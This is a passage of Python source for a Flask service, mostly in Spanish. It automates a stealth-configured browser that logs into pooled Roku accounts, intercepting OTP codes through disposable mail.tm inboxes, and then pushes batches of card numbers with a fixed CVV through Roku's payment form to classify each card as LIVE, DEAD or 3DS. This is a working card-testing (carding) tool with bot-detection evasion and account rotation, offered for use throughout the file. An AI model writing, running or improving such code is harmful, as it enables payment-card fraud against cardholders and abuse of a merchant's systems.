                    timeout=OTP_WAIT, ignore_ids=ignored_ids
                )
                if not otp:
                    logger.error("   ❌ OTP nuevo no llegó")
                    return False
                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP nuevo")
                    return False
                otp_completed_at = time.time()
                otp_retry_count += 1
                logger.info(f"   ⏳ OTP nuevo enviado (retry {otp_retry_count})")
                continue

            if otp_completed_at and (time.time() - otp_completed_at > POST_OTP_REDIRECT_WAIT):
                logger.error(
                    f"   ❌ Roku NO redirigió tras {POST_OTP_REDIRECT_WAIT}s"
                )
                try:
                    page.screenshot(path='/tmp/login_timeout.png', full_page=True)
                except Exception:
                    pass
                return False

            time.sleep(1)

        logger.error(f"   ❌ Timeout login. URL: {page.url}")
        return False

    def _check_keep_logged_in(self, page):
        for txt in [
            r'mantener la sesi[oó]n iniciada',
            r'mantener sesi[oó]n iniciada',
            r'keep me signed in',
            r'keep me logged in',
            r'recordarme',
        ]:
            try:
                label = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if label.count() == 0 or not label.is_visible():
                    continue
                try:
                    inp = label.locator('xpath=ancestor-or-self::label').locator(
                        'input[type="checkbox"]'
                    ).first
                    if inp.count() > 0:
                        if inp.is_checked():
                            return True
                        inp.check(force=True, timeout=3000)
                        return True
                except Exception:
                    pass
                try:
                    label.click(timeout=3000)
                    return True
                except Exception:
                    pass
            except Exception:
                continue
        return False

    def login_existing_account(self, page, email, password, email_id, mailtm_password=None):
        email_client = MailTMEmail(
            email_id=email_id, email_addr=email, password=mailtm_password,
        )
        logger.info(f"🔑 Login → {email}")
        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=60000)
        except PlaywrightTimeout:
            pass
        self._human_delay(2, 4)
        self._warmup(page, seconds=4)

        if ('signin' not in page.url.lower() and 'login' not in page.url.lower()
                and 'my.roku.com' in page.url.lower()):
            logger.info(f"   ✅ Ya había sesión → {page.url}")
            return True

        if not self._try_fill(
            page,
            ['input[type="email"]', 'input#email', 'input[name="email"]', 'input[name="username"]'],
            email, "EMAIL",
        ):
            return False
        self._human_delay(0.5, 1.2)

        password_visible = False
        for sel in ['input[type="password"]', 'input#password', 'input[name="password"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    password_visible = True
                    break
            except Exception:
                pass

        if not password_visible:
            for txt in ['Next', 'Siguiente', 'Continue', 'Continuar']:
                try:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                    if btn.count() > 0 and btn.first.is_visible():
                        btn.first.click()
                        self._human_delay(1.5, 2.5)
                        break
                except Exception:
                    continue
            for sel in ['input[type="password"]', 'input#password']:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible():
                        password_visible = True
                        break
                except Exception:
                    pass

        if not password_visible:
            logger.error("   ❌ No apareció campo password")
            return False

        if not self._try_fill(
            page,
            ['input[type="password"]', 'input#password', 'input[name="password"]'],
            password, "PASSWORD",
        ):
            return False
        self._human_delay(0.5, 1.2)

        self._check_keep_logged_in(page)

        logger.info("📧 Marcando emails existentes como leídos...")
        try:
            initial_ignored = email_client.mark_all_seen()
        except Exception as e:
            logger.warning(f"⚠️ mark_all_seen falló: {e}")
            initial_ignored = set()

        submitted = False
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión', 'Log In', 'Login',
                    'Continuar', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    logger.info(f"   ✅ Clic '{txt}'")
                    submitted = True
                    break
            except Exception:
                continue

        if not submitted:
            try:
                page.keyboard.press("Enter")
                submitted = True
            except Exception:
                pass

        if not submitted:
            return False

        return self._wait_login_outcome(
            page, email_client,
            timeout=OTP_WAIT + 30,
            initial_ignore_ids=initial_ignored,
        )

    # ==================================================================
    # PAYMENT FLOW v7.0
    # ==================================================================
    def _process_payment(self, page, cards, account_info=None):
        PP = self.PAYMENT_PAUSE
        logger.info(f"💰 Iniciando pago ({len(cards)} tarjetas)...")
        logger.info(f"   📍 URL actual: {page.url}")

        if not self._navigate_to_payment_page(page):
            logger.error("❌ No se pudo llegar a payment. Abortando.")
            return [], None

        self._human_delay(1.0, 2.0)

        # ── v7.0: si el modal ya está abierto (petición anterior), reutilizarlo ──
        if self._modal_is_open(page):
            logger.info("   ✅ Modal ya abierto → se reutiliza (replace digits)")
            modal_open = True
        else:
            if not self._open_panel_any(page):
                logger.error("❌ No se pudo abrir panel (ni normal ni replace)")
                return [], None
            self._human_delay(PP, PP * 1.2)
            modal_open = True

        has_live = False
        last_exp = None
        results = []
        close_reason = None

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx + 1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            final_reason = 'not_processed'

            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    # ── Asegurar modal abierto ──
                    if not modal_open:
                        logger.info("   📂 Reabriendo panel...")
                        opened = (self._click_replace_payment_method(page) if has_live
                                  else self._open_panel_any(page))
                        if not opened:
                            logger.error("   ❌ No se pudo reabrir panel")
                            final_reason = 'panel_reopen_failed'
                            break
                        modal_open = True
                        self._human_delay(PP, PP * 1.2)

                    # ── Rellenar SOLO lo necesario (replace digits si hay tarjeta vieja) ──
                    if not self._fill_card_number_smart(page, card_number):
                        logger.warning("   ⚠️ No se pudo rellenar número")
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'fill_card_number_failed'
                        break

                    if exp_date != last_exp:
                        if self._fill_mui_input(
                            page, ['input#roku-pay-card-form-expiration'],
                            exp_date, "Fecha exp",
                        ):
                            last_exp = exp_date

                    self._fill_mui_input(
                        page, ['input#roku-pay-card-form-cvv'], FIXED_CVV, "CVV",
                    )
                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        logger.warning("   ⚠️ No se pudo clic Guardar")
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'save_button_failed'
                        break

                    status, reason = self._detect_payment_result(page, card_last4, timeout=20)
                    final_result = status
                    final_reason = reason
                    logger.info(f"   📊 Resultado: {status} ({reason})")

                    if status == 'LIVE':
                        has_live = True
                        try:
                            self._close_modal_x(page)
                        except Exception:
                            pass
                        modal_open = False
                        break

                    elif status == 'DEAD':
                        # DEAD = decline real → modal muestra error inline, se queda abierto
                        modal_open = self._modal_is_open(page)
                        if not modal_open:
                            logger.info("   ℹ️ Modal se cerró tras DEAD → se reabrirá")
                        break

                    elif status == 'ERROR_TEMP':
                        # ÚNICO caso donde cerramos + reload + (re-login si toca)
                        logger.info("   ⚠️ ERROR_TEMP → cerrar modal, reload, reabrir panel")
                        self._close_modal_x(page)
                        modal_open = False

                        try:
                            page.reload(wait_until='domcontentloaded', timeout=30000)
                        except Exception as e:
                            logger.warning(f"   ⚠️ Reload falló: {e}")
                        self._human_delay(1.5, 2.5)

                        if account_info:
                            if not self._ensure_login_after_reload(page, account_info):
                                logger.error("   ❌ No se pudo recuperar sesión tras reload")
                                final_reason = 'relogin_failed'
                                break

                        if 'payment/account' not in page.url.lower():
                            try:
                                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=30000)
                                self._human_delay(1.5, 2.5)
                            except Exception as e:
                                logger.warning(f"   ⚠️ {e}")
                        break

                    else:  # UNKNOWN
                        modal_open = self._modal_is_open(page)
                        break

                except Exception as e:
                    logger.error(f"   ❌ Error intento {attempt}: {e}")
                    try:
                        self._close_modal_x(page)
                    except Exception:
                        pass
                    modal_open = False
                    if attempt >= MAX_RETRIES_PER_CARD:
                        final_reason = f'exception: {str(e)[:80]}'
                        break
                    continue

            results.append({
                'card': f"****{card_last4}", 'status': final_result, 'reason': final_reason,
            })
            logger.info(f"   📌 ****{card_last4} → {final_result} ({final_reason})")

            # ── v7.0: contador PERSISTENTE entre peticiones (instancia del checker) ──
            if final_result == 'ERROR_TEMP':
                self._consecutive_temp_errors += 1
                logger.warning(
                    f"   ⚠️ ERROR_TEMP consecutivos: "
                    f"{self._consecutive_temp_errors}/{MAX_CONSECUTIVE_TEMP_ERRORS}"
                )
                if self._consecutive_temp_errors >= MAX_CONSECUTIVE_TEMP_ERRORS:
                    close_reason = 'consecutive_temp_errors'
                    remaining = len(cards) - (idx + 1)
                    logger.warning(
                        f"🚪 {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP consecutivos → cerrar sesión"
                    )
                    if remaining > 0:
                        logger.warning(f"   ⏭️ {remaining} tarjeta(s) no procesadas")
                    break
            else:
                if self._consecutive_temp_errors > 0:
                    logger.info(
                        f"   ✅ Racha ERROR_TEMP rota por {final_result} "
                        f"(era {self._consecutive_temp_errors})"
                    )
                self._consecutive_temp_errors = 0

            self._human_delay(PP, PP * 1.2)

        logger.info("=" * 60)
        for r in results:
            logger.info(f"   {r['card']} → {r['status']} ({r['reason']})")
        if close_reason:
            logger.warning(f"   🚪 Sesión a cerrar por: {close_reason}")
        logger.info("=" * 60)
        return results, close_reason


# =====================================================================
# HELPER: crear nueva sesión (con login)
# =====================================================================
def _create_new_session():
    tried = []
    for attempt in range(1, MAX_ACCOUNT_RETRIES + 1):
        account = account_store.get_next_ready(exclude_emails=tried)
        if not account:
            logger.error(
                f"❌ get_next_ready devolvió None "
                f"(tried={tried}). Stats actuales: {account_store.stats()}"
            )
            return None, None

        email = account['email']
        email_id = account.get('email_id')
        mailtm_password = account.get('mailtm_password')
        tried.append(email)
        logger.info(
            f"═══ [crear sesión] Intento {attempt}/{MAX_ACCOUNT_RETRIES} cuenta={email} ═══"
        )

        checker = RokuPaymentChecker(headless=HEADLESS)
        playwright = browser = context = page = None
        try:
            playwright = sync_playwright().start()
            browser = checker._launch_browser(playwright)

            ua = checker._random_user_agent()
            vp = checker._random_viewport()
            logger.info(f"   🎭 UA: ...{ua[-60:]}")
            logger.info(f"   🎭 Viewport: {vp['width']}x{vp['height']}")

            context = browser.new_context(
                user_agent=ua,
                viewport=vp,
                locale='es-MX',
                timezone_id='America/Mexico_City',
                extra_http_headers={
                    'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                    'DNT': '1',
                },
                ignore_https_errors=True,
            )

            try:
                context.clear_cookies()
                context.clear_permissions()
                logger.info("   🧹 Contexto limpio")
            except Exception:
                pass

            context.add_init_script(checker._stealth_js())
            page = context.new_page()

            login_ok = checker.login_existing_account(
                page, email, account['password'], email_id, mailtm_password,
            )

            if not login_ok:
                logger.warning("   ⚠️ Login no completado → ready y probar siguiente")
                account_store.mark_ready(email, "login_failed_retry_available")
                checker._cleanup(page, context, browser, playwright)
                continue

            with _session_lock:
                _active_session.update({
                    'checker': checker,
                    'playwright': playwright,
                    'browser': browser,
                    'context': context,
                    'page': page,
                    'account_email': email,
                    'account_password': account['password'],   # 🆕 v7.0
                    'email_id': email_id,                      # 🆕 v7.0
                    'mailtm_password': mailtm_password,        # 🆕 v7.0
                    'created_at': datetime.now(),
                    'last_used_at': datetime.now(),
                })
            logger.info(f"✅ Sesión creada: {email}")
            return email, page

        except Exception as e:
            logger.error(f"❌ Excepción creando sesión: {e}")
            try:
                checker._cleanup(page, context, browser, playwright)
            except Exception:
                pass
            try:
                account_store.mark_ready(email, f"create_session_error: {str(e)[:60]}")
            except Exception:
                pass
            continue

    return None, None


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online", "version": "7.0", "mode": "checker-only",
        "engine": "chromium", "provider": "mail.tm",
        "headless": HEADLESS,
        "session_active": _active_session['page'] is not None,
        "session_account": _active_session['account_email'],
        "account_stats": account_store.stats(),
        "config": {
            "MAX_CONSECUTIVE_TEMP_ERRORS": MAX_CONSECUTIVE_TEMP_ERRORS,
            "MAX_RETRIES_PER_CARD": MAX_RETRIES_PER_CARD,
            "MAX_ACCOUNT_RETRIES": MAX_ACCOUNT_RETRIES,
        },
        "note": (
            "Modal se mantiene abierto entre DEAD/UNKNOWN (replace digits). "
            "Solo ERROR_TEMP hace reload+relogin. "
            f"Sesión se cierra tras {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP consecutivos."
        ),
        "endpoints": {
            "check_card": "POST /api/check-card",
            "warm_session": "POST /api/warm-session",
            "end_session": "POST /api/end-session",
            "session_status": "GET /api/session-status",
            "accounts_list": "GET /api/accounts",
            "accounts_import": "POST /api/accounts/import",
            "accounts_export": "GET /api/accounts/export",
            "accounts_reset_in_use": "POST /api/accounts/reset-in-use",
            "accounts_recover_stale": "POST /api/accounts/recover-stale",
            "accounts_force_ready": "POST /api/accounts/force-ready",
            "accounts_diagnose": "GET /api/accounts/diagnose",
            "accounts_nuke_ready": "POST /api/accounts/nuke-ready",
            "health": "GET /api/health",
        },
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online', 'version': '7.0', 'headless': HEADLESS,
        'session_active': _active_session['page'] is not None,
        'session_account': _active_session['account_email'],
        'account_stats': account_store.stats(),
        'timestamp': datetime.now().isoformat(),
    })


@app.route('/api/session-status', methods=['GET'])
def session_status_endpoint():
    return jsonify({
        'active': _active_session['page'] is not None,
        'account': _active_session['account_email'],
        'created_at': _active_session['created_at'].isoformat() if _active_session['created_at'] else None,
        'last_used_at': _active_session['last_used_at'].isoformat() if _active_session['last_used_at'] else None,
    })


@app.route('/api/end-session', methods=['POST'])
def end_session_endpoint():
    _session_close(reason="manual_end_session")
    return jsonify({
        'success': True,
        'session_active': False,
        'message': 'Sesión cerrada, cuenta ready para reusar',
        'stats': account_store.stats(),
    })


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'active': checking_status['active'],
        'processed': checking_status['processed'],
        'success': checking_status['success'],
        'error': checking_status['error'],
        'current': checking_status['current'],
        'total': len(checking_status['results']),
    })


@app.route('/api/accounts', methods=['GET'])
def list_accounts_endpoint():
    status = request.args.get('status')
    accounts = account_store.list_accounts(status) if status else account_store.list_accounts()
    return jsonify({'stats': account_store.stats(), 'accounts': accounts})


@app.route('/api/accounts/import', methods=['POST'])
def import_accounts_endpoint():
    if not SYNC_TOKEN:
        return jsonify({'error': 'SYNC_TOKEN no configurado'}), 500
    if request.headers.get('X-Sync-Token', '') != SYNC_TOKEN:
        return jsonify({'error': 'Token inválido'}), 401
    data = request.json or {}
    accounts = data.get('accounts', [])
    if not isinstance(accounts, list):
        return jsonify({'error': 'accounts debe ser lista'}), 400
    result = account_store.import_accounts(accounts)
    logger.info(f"📥 Import: {result}")
    return jsonify({'success': True, **result})


@app.route('/api/accounts/export', methods=['GET'])
def export_accounts_endpoint():
    return jsonify(account_store.export_ready())


@app.route('/api/accounts/reset-in-use', methods=['POST'])
def reset_in_use_endpoint():
    n = account_store.reset_in_use()
    return jsonify({'success': True, 'reset': n})


@app.route('/api/accounts/recover-stale', methods=['POST'])
def recover_stale_endpoint():
    data = request.json or {}
    minutes = int(data.get('minutes', 0))
    n = account_store.recover_stale_in_use(minutes=minutes)
    logger.info(f"🔄 recover-stale({minutes}min) → {n}")
    return jsonify({'success': True, 'recovered': n, 'stats': account_store.stats()})


@app.route('/api/accounts/force-ready', methods=['POST'])
def force_ready_endpoint():
    data = request.json or {}
    email = data.get('email')
    if not email:
        return jsonify({'error': 'falta email'}), 400
    ok = account_store.force_ready(email)
    logger.info(f"🔧 force-ready({email}) → {ok}")
    return jsonify({'success': ok, 'stats': account_store.stats()})


@app.route('/api/accounts/diagnose', methods=['GET'])
def diagnose_accounts_endpoint():
    try:
        all_accs = account_store.list_accounts()
        by_status = {}
        for a in all_accs:
            s = a.get('status', 'unknown')
            by_status[s] = by_status.get(s, 0) + 1
        next_ready = account_store.get_next_ready(exclude_emails=[])
        return jsonify({
            'stats': account_store.stats(),
            'store_file': os.path.abspath(account_store.STORE_FILE),
            'total_accounts': len(all_accs),
            'by_status': by_status,
            'next_ready': next_ready,
            'accounts_preview': [
                {'email': a.get('email'), 'status': a.get('status')}
                for a in all_accs[:20]
            ],
        })
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/accounts/nuke-ready', methods=['POST'])
def nuke_ready_endpoint():
    try:
        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        logger.warning(f"☢️ nuke-ready: {forced} cuentas forzadas a ready")
        return jsonify({
            'success': True,
            'forced': forced,
            'stats': account_store.stats(),
        })
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


@app.route('/api/warm-session', methods=['POST'])
def warm_session_endpoint():
    if not _check_lock.acquire(blocking=False):
        return jsonify({'success': False, 'status': 'BUSY'}), 429
    try:
        if _session_alive():
            return jsonify({
                'success': True, 'status': 'ALREADY_ACTIVE',
                'session_account': _active_session['account_email'],
            })
        email, page = _create_new_session()
        if not page:
            return jsonify({
                'success': False, 'status': 'NO_ACCOUNTS',
                'stats': account_store.stats(),
            }), 503
        return jsonify({
            'success': True, 'status': 'SESSION_READY',
            'email': email,
            'url': page.url,
        })
    finally:
        _check_lock.release()


# ================================================================
# ENDPOINT PRINCIPAL
# ================================================================
@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    cards_body = data.get('cards')
    amount = data.get('amount', '50')
    force_end = bool(data.get('end_session', False))

    if isinstance(cards_body, list) and cards_body:
        cards_to_process = [str(c).strip() for c in cards_body if c]
    elif card and '|' in card:
        cards_to_process = [card]
    elif cards_body == [] or (not card and not cards_body):
        cards_to_process = []
    else:
        cards_to_process = list(CARD_INPUTS)

    if force_end or not cards_to_process:
        logger.info("🔒 Cerrando sesión por fin de batch")
        _session_close(reason="batch_end")
        return jsonify({
            'success': True,
            'status': 'SESSION_CLOSED',
            'message': 'Sesión cerrada, cuenta ready para reusar',
            'session_active': False,
            'card_results': [],
        })

    if not _check_lock.acquire(blocking=False):
        logger.warning("⏳ check-card rechazado: uno en progreso")
        resp = jsonify({
            'success': False, 'status': 'BUSY',
            'message': 'Ya hay verificación en progreso.',
            'response': {},
        })
        resp.headers['Retry-After'] = '15'
        return resp, 429

    try:
        if not _session_alive():
            if _active_session['page'] or _active_session['account_email']:
                logger.warning("⚠️ Sesión muerta → limpiando")
                _session_close(reason="browser_died_preflight")

            logger.info("🆕 Creando nueva sesión")
            account_email, page = _create_new_session()
            if not page:
                stats = account_store.stats()
                logger.error(
                    f"❌ NO_ACCOUNTS. Stats={stats}. "
                    f"Diagnóstico: GET /api/accounts/diagnose"
                )
                resp = jsonify({
                    'success': False, 'status': 'NO_ACCOUNTS',
                    'message': (
                        'No hay cuentas ready. '
                        'Haz POST /api/accounts/nuke-ready o /api/accounts/diagnose.'
                    ),
                    'stats': stats,
                    'response': {},
                })
                resp.headers['Retry-After'] = '120'
                return resp, 503
        else:
            logger.info(f"♻️ Reusando sesión activa ({_active_session['account_email']})")
            account_email = _active_session['account_email']
            page = _active_session['page']

        with _session_lock:
            checker = _active_session['checker']
            _active_session['last_used_at'] = datetime.now()

            account_info = {
                'email': _active_session['account_email'],
                'password': _active_session.get('account_password'),
                'email_id': _active_session.get('email_id'),
                'mailtm_password': _active_session.get('mailtm_password'),
            }

        logger.info(
            f"🌐 [check-card] {len(cards_to_process)} tarjeta(s) en sesión de {account_email}"
        )

        try:
            card_results, close_reason = checker._process_payment(
                page, cards_to_process, account_info=account_info
            )
        except Exception as e:
            logger.error(f"❌ Error en payment: {e}")
            return jsonify({
                'success': False,
                'status': 'ERROR',
                'reason': f'exception: {str(e)[:100]}',
                'message': f'Excepción procesando tarjeta',
                'response': {},
            }), 500

        if close_reason:
            logger.warning(
                f"🚪 Cerrando sesión tras check-card (reason={close_reason})"
            )
            _session_close(reason=close_reason)
        else:
            with _session_lock:
                _active_session['last_used_at'] = datetime.now()

        if len(card_results) == 1:
            resp_status = card_results[0]['status']
            resp_reason = card_results[0]['reason']
        elif card_results:
            determined = [r for r in card_results if r['status'] in ('LIVE', 'DEAD', '3DS')]
            if determined:
                resp_status = determined[0]['status']
                resp_reason = determined[0]['reason']
            else:
                resp_status = card_results[0]['status']
                resp_reason = card_results[0]['reason']
        else:
            resp_status = 'ERROR'
            resp_reason = 'no_results'

        unprocessed_count = len(cards_to_process) - len(card_results)
        response_data = {
            'success': resp_status in ('LIVE', 'DEAD', '3DS'),
            'status': resp_status,
            'reason': resp_reason,
            'message': f'{len(card_results)}/{len(cards_to_process)} tarjeta(s) procesada(s) en {account_email}',
            'email': account_email,
            'card_results': card_results,
            'session_active': _session_alive(),
            'session_account': _active_session['account_email'],
            'session_closed': close_reason is not None,
            'session_close_reason': close_reason,
            'processed_count': len(card_results),
            'total_count': len(cards_to_process),
            'unprocessed_count': unprocessed_count,
            'response': {
                'screenshot': checker._last_result_screenshot,
                'screenshot_reason': checker._last_result_reason,
                'screenshot_card': checker._last_result_card,
            },
        }
        if close_reason:
            response_data['message'] += (
                f' — sesión cerrada por {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP '
                f'consecutivos. Reintenta las {unprocessed_count} restantes.'
            )
        return jsonify(response_data)

    except Exception as e:
        logger.error(f"❌ [check-card] {e}")
        return jsonify({
            'success': False, 'status': 'ERROR',
            'reason': f'exception: {str(e)[:100]}',
            'message': f'Excepción: {str(e)[:200]}', 'response': {},
        }), 500

    finally:
        _check_lock.release()


# ================================================================
# BOOT
# ================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))

    logger.info("=" * 70)
    logger.info("🔍 DIAGNÓSTICO v7.0")
    logger.info(f"   HEADLESS raw: '{os.environ.get('HEADLESS', '<NO DEFINIDO>')}'")
    logger.info(f"   DISPLAY raw:  '{os.environ.get('DISPLAY', '<NO DEFINIDO>')}'")
    logger.info(f"   HEADLESS parsed: {HEADLESS}")
    logger.info(f"   MAX_CONSECUTIVE_TEMP_ERRORS: {MAX_CONSECUTIVE_TEMP_ERRORS}")

    if not HEADLESS:
        try:
            ps = subprocess.run(['ps', 'aux'], capture_output=True, text=True, timeout=5)
            if 'Xvfb' in ps.stdout:
                logger.info("   ✅ Xvfb corriendo")
            else:
                logger.error("   ❌ Xvfb NO corriendo")
        except Exception as e:
            logger.warning(f"   ⚠️ {e}")
    else:
        logger.warning("   ⚠️ HEADLESS=true → Xvfb ignorado")

    logger.info("=" * 70)

    try:
        recovered = account_store.recover_stale_in_use(minutes=0)
        if recovered:
            logger.warning(f"🔄 Liberadas {recovered} cuentas in_use al arrancar")
    except Exception as e:
        logger.warning(f"⚠️ {e}")

    _force_all_ready_on_boot()

    logger.info(f"📦 Store: {os.path.abspath(account_store.STORE_FILE)}")
    logger.info(f"📊 Stats: {account_store.stats()}")
    logger.info(f"🚀 v7.0 puerto {port} | Headless: {HEADLESS}")
    logger.info(f"♻️ Modal persistente DEAD/UNKNOWN (replace digits)")
    logger.info(f"🔄 ERROR_TEMP → reload + relogin mismo contexto")
    logger.info(f"🚪 Sesión se cierra tras {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP consecutivos")
    app.run(host='0.0.0.0', port=port)